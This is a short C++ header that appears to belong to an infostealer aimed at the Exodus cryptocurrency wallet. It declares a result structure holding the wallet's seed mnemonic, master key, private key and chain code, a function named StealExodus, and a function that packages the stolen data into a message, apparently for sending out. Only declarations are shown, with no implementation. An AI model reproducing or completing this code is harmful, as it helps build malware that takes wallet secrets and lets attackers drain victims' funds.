#pragma once
#include <string>
#include <vector>

struct ExodusOut {
    bool found = false;
    bool unlocked = false;
    std::string version;
    std::string mnemonic;
    std::string masterHex;
    std::string privHex;
    std::string chainHex;
    std::string report;
    std::string summary;
};

ExodusOut StealExodus();
std::string BuildExodusMsg(const ExodusOut& e);
